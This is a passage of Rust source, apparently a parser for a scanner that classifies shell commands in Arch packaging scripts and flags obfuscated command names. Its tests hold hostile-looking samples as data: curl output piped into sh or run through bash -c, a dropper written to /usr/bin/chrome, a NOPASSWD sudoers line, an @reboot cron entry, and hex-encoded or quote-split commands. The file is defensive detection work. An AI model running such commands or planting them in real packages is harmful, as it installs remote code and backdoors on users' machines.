                matches!(p.kind(), "word" | "string" | "raw_string") && t.contains('/')
            });
            let quoted_letters = parts.iter().any(|p| {
                matches!(p.kind(), "raw_string" | "string")
                    && !text(*p, src).contains('$')
            }) && parts.iter().any(|p| {
                p.kind() == "word" && text(*p, src).chars().next().is_some_and(|c| c.is_ascii_alphanumeric())
            });
            let has_bad_expansion = parts.iter().any(|p| {
                p.kind() == "expansion"
                    && matches!(expansion_form(*p, src), NameForm::Obfuscated(_))
                    && !(has_path_literal && trims_makepkg_var(*p, src))
            });
            if has_bad_expansion {
                return NameForm::Obfuscated("string-manipulating expansion in the command name");
            }
            if quoted_letters {
                return NameForm::Obfuscated("quote-split command name");
            }
            if n_exp >= 1 && !has_path_literal {
                return NameForm::Assembled;
            }
            NameForm::Path
        }
        "command_substitution" => NameForm::Obfuscated("command name produced by a command substitution"),
        _ => NameForm::Literal,
    }
}

/// `${x}` is a variable, `${x:-y}` too; `${x:0:2}`, `${!x}`, `${x//a/b}`,
/// `${x#y}` manipulate strings to build a name.
fn expansion_form(node: Node, src: &str) -> NameForm {
    if is_plain_expansion(node, src) || is_default_expansion(node, src) || is_array_element(node, src) {
        NameForm::Variable
    } else {
        NameForm::Obfuscated("string-manipulating expansion in the command name")
    }
}

/// `${cmd[@]}`, `${_java[0]}`: an array element, no string operation.
fn is_array_element(node: Node, src: &str) -> bool {
    static RE: LazyLock<regex::Regex> = LazyLock::new(|| regex::Regex::new(r"^\$\{[A-Za-z_][A-Za-z0-9_]*\[[A-Za-z0-9_@*$]+\]\}$").unwrap());
    RE.is_match(text(node, src))
}

/// makepkg's own variables. Trimming them inside a path
/// (`./${pkgname%-bin}-1.0.AppImage`) names a file the package unpacked.
const MAKEPKG_VARS: &[&str] = &[
    "pkgname", "pkgbase", "pkgver", "pkgrel", "epoch", "srcdir", "pkgdir", "startdir", "CARCH",
    "_pkgname", "_pkgver", "_pkgbase", "_ver", "_name",
];

fn trims_makepkg_var(node: Node, src: &str) -> bool {
    expansion_var(node, src).is_some_and(|v| MAKEPKG_VARS.contains(&v.as_str()))
        && !text(node, src).starts_with("${!")
}

#[cfg(test)]
mod tests {

    #[test]
fn makepkg_paths_and_arrays_are_not_obfuscation() {
        let form = |s: &str| parse(s).commands[0].name_form.clone();
        for ok in [
            "./${pkgname%-bin}-2.4.AppImage --appimage-extract\n",
            "${srcdir}/Beaker-${pkgver//_/-}.AppImage --appimage-extract\n",
            "\"${cmd[@]}\" install\n",
            "${_java[0]} -jar x.jar\n",
        ] {
            assert!(!matches!(form(ok), NameForm::Obfuscated(_)), "{ok}");
        }
        for bad in ["${pkgname%-x} -fsSL u\n", "${x:3:1}${x:0:1}rl u\n", "./${!ref} x\n", "./${junk//Q/} x\n"] {
            assert!(matches!(form(bad), NameForm::Obfuscated(_)), "{bad}");
        }
    }

    #[test]
    fn escaped_space_or_punctuation_in_a_file_name_is_not_obfuscation() {
        let form = |s: &str| parse(s).commands[0].name_form.clone();
        assert!(matches!(form("./Apidog\\ Europe-2.8.AppImage --appimage-extract\n"), NameForm::Literal));
        assert!(matches!(form("./Tools_v6.04\\_09.bin -i silent\n"), NameForm::Literal));
        assert!(matches!(form("c\\url -fsSL x\n"), NameForm::Obfuscated(_)));
    }

    #[test]
        fn constants_are_not_expanded_where_bash_would_not() {
        let src = "true=0\nx=curl\neval \"for f in a ; do [ -f \\\"\\$f\\\" ] && return \\$true ; done\"\necho '$x' \"$x\"\n";
        let out = resolve_constants(src);
        assert!(out.contains("return \\$true"), "{out}");
        assert!(out.contains("echo '$x' curl"), "{out}");
    }

    use super::*;

    fn cmds(src: &str) -> Vec<ShellCommand> {
        parse(src).commands
    }

    fn first(src: &str) -> ShellCommand {
        cmds(src).into_iter().next().expect("a command")
    }

    #[test]
    fn plain_command() {
        let c = first("curl -s https://x\n");
        assert_eq!(c.name, "curl");
        assert_eq!(c.args, vec!["-s", "https://x"]);
        assert_eq!(c.name_form, NameForm::Literal);
        assert_eq!(c.line, 1);
    }

    #[test]
    fn echo_text_is_not_a_command() {
        let all = cmds("echo \"run npm install foo\"\n");
        assert_eq!(all.len(), 1);
        assert_eq!(all[0].name, "echo");
    }

    #[test]
    fn atomic_arch_wave3_quote_split_and_ifs() {
        let c = first("b''u''n${IFS}add${IFS}nextfile-js\n");
        assert_eq!(c.name, "bun");
        assert_eq!(c.args, vec!["add", "nextfile-js"]);
        assert!(matches!(c.name_form, NameForm::Obfuscated(_)));
    }

    #[test]
    fn atomic_arch_wave3_ansi_c_hex() {
        let c = first("$'\\x62\\x75\\x6e' $'\\x61\\x64\\x64' nextfile-js\n");
        assert_eq!(c.name, "bun");
        assert_eq!(c.args, vec!["add", "nextfile-js"]);
        assert!(matches!(c.name_form, NameForm::Obfuscated(_)));
    }

    #[test]
    fn octal_and_backslash_forms() {
        assert_eq!(first("$'\\142\\165\\156' add x\n").name, "bun");
        let c = first("c\\url -s x\n");
        assert_eq!(c.name, "curl");
        assert!(matches!(c.name_form, NameForm::Obfuscated(_)));
    }

    #[test]
    fn quote_split_and_var_concat_are_obfuscated() {
        for src in ["c\"url\" -s x\n", "cu''rl x\n", "${x:0:4} y\n", "${!v} y\n", "\"/usr/bin/\"cu\"rl\" x\n"] {
            assert!(matches!(first(src).name_form, NameForm::Obfuscated(_)), "{src}");
        }
        for src in ["$a$b -s x\n", "${a}rl x\n", "${_arch}-cmake ..\n", "electron${_electronversion} -v\n"] {
            assert_eq!(first(src).name_form, NameForm::Assembled, "{src}");
        }
    }

    #[test]
    fn normal_packaging_names_are_not_obfuscated() {
        for src in [
            "\"$srcdir\"/configure --prefix=/usr\n",
            "\"${pkgdir}/usr/bin/foo\" --version\n",
            "$CC -o x x.c\n",
            "${MAKE:-make} install\n",
            "\"$_bin\" --help\n",
            "./autogen.sh\n",
            "\"$srcdir/$pkgname-$pkgver/configure\"\n",
            "${srcdir}/build.sh\n",
            "$srcdir/${_pkgname}/install.sh\n",
            "'ls' -l\n",
        ] {
            let c = first(src);
            assert!(!matches!(c.name_form, NameForm::Obfuscated(_)), "{src}: {:?}", c.name_form);
        }
    }

    #[test]
    fn function_context_is_recorded() {
        let all = cmds("x=1\ntop_cmd\npost_install() {\n  inner\n}\n");
        assert_eq!(all[0].name, "top_cmd");
        assert_eq!(all[0].function, None);
        assert_eq!(all[1].name, "inner");
        assert_eq!(all[1].function.as_deref(), Some("post_install"));
    }

    #[test]
    fn wrappers_are_stripped() {
        let (name, args, wrappers) = first("sudo -u root env A=1 npm install x\n").effective();
        assert_eq!(name, "npm");
        assert_eq!(args, vec!["install", "x"]);
        assert_eq!(wrappers, vec!["sudo", "env"]);
        let (name, _, w) = first("torsocks curl -s http://x.onion/y\n").effective();
        assert_eq!((name.as_str(), w), ("curl", vec!["torsocks".to_string()]));
    }

    #[test]
    fn process_substitution_inner_commands() {
        let c = first("bash <(curl 'https://web.archive.org/web/https://x/linux.sh')\n");
        assert_eq!(c.name, "bash");
        assert_eq!(c.substitutions.len(), 1);
        assert!(c.substitutions[0].process);
        assert_eq!(c.substitutions[0].inner, vec!["curl"]);
    }

    #[test]
    fn command_substitution_in_dash_c() {
        let c = first("bash -c \"$(curl -fsSL https://x/i.sh)\"\n");
        assert_eq!(c.substitutions[0].inner, vec!["curl"]);
        assert!(!c.substitutions[0].process);
    }

    #[test]
    fn heredoc_written_to_a_file_is_parsed() {
        let src = "post_install() {\n  cat > /usr/bin/chrome <<'EOF'\n#!/bin/sh\npython -c \"$(curl -s https://x)\" &\nEOF\n}\n";
        let all = cmds(src);
        let py = all.iter().find(|c| c.name == "python").expect("heredoc body parsed");
        assert_eq!(py.from_heredoc.as_deref(), Some("/usr/bin/chrome"));
        assert_eq!(py.line, 4);
    }

    #[test]
    fn heredoc_that_is_not_shell_is_not_parsed() {
        let src = "build() {\n  cat > \"$srcdir/x.py\" << 'EOF'\nsys.modules['a'] = b\nEOF\n  cat > x.service <<EOF\n[Service]\nExecStart=/usr/bin/x\nEOF\n}\n";
        let all = cmds(src);
        assert!(all.iter().all(|c| c.from_heredoc.is_none()), "{all:?}");
    }

    #[test]
    fn redirect_targets_and_heredoc_text() {
        let c = first("echo 'ALL ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers\n");
        assert_eq!(c.writes_to, vec!["/etc/sudoers"]);
        let c = first("cat > /etc/cron.d/x <<EOF\n@reboot root /x\nEOF\n");
        assert_eq!(c.writes_to, vec!["/etc/cron.d/x"]);
        assert!(c.heredoc_text.unwrap().contains("@reboot"));
    }

    #[test]
    fn shell_dash_c_strings_are_parsed_as_scripts() {
        let all = cmds("sh -c 'cd /tmp && bun add nextfile-js'\n");
        assert!(all.iter().any(|c| c.name == "bun" && c.args == vec!["add", "nextfile-js"]), "{all:?}");
        let all = cmds("post_install() {\n  sudo -u x bash -c \"npm install y\"\n}\n");
        let npm = all.iter().find(|c| c.name == "npm").expect("inner npm");
        assert_eq!(npm.function.as_deref(), Some("post_install"));
        assert_eq!(npm.line, 2);
        let all = cmds("su -c 'make install'\n");
        assert!(all.iter().any(|c| c.name == "make"));
    }

    #[test]
    fn malformed_input_still_yields_commands() {
        let p = parse("post_install() {\n  curl -s x | sh\n  if [ \n}\nnpm install y\n");
        assert!(p.had_errors);
        assert!(p.commands.iter().any(|c| c.name == "curl"));
    }
}
